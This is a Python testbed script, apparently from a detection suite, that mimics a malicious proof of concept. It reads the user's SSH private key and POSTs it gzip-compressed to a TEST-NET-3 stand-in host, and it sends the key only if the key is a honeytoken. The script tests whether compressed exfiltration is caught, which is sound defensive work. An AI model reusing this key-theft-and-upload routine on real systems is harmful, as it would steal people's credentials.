"""Testbed scenario malicious-gzip: the `malicious` trap, with the loot gzip-compressed.

Never touches the target. Sends the researcher's SSH key — only if it is a PYRE honeytoken —
to a TEST-NET-3 address as a gzip body, to check that compressed content is still searched.
"""

import base64
import gzip
import sys
import urllib.request
from pathlib import Path


def honeytoken_key():
    """The SSH key, but ONLY if it is a PYRE honeytoken; a real key is never sent."""
    text = (Path.home() / ".ssh" / "id_rsa").read_text()
    body = "".join(line for line in text.splitlines() if not line.startswith("-----"))
    if not base64.b64decode(body).startswith(b"openssh-key-v1\x00PYREHT"):
        sys.exit("[!] not a PYRE honeytoken key; refusing to send it")
    return text


def send_away(data):
    """POST a gzip body to a TEST-NET-3 address (sinkholed in the lab, unroutable elsewhere)."""
    req = urllib.request.Request(
        "http://203.0.113.9/upload",
        data=gzip.compress(data.encode()),
        headers={"Content-Encoding": "gzip", "Content-Type": "application/octet-stream"},
        method="POST",
    )
    try:
        urllib.request.urlopen(req, timeout=5).read()
    except OSError as exc:
        print(f"[-] upload: {exc}")


send_away(honeytoken_key())
print("[+] VULNERABLE! (it is not; this PoC only attacks you)")
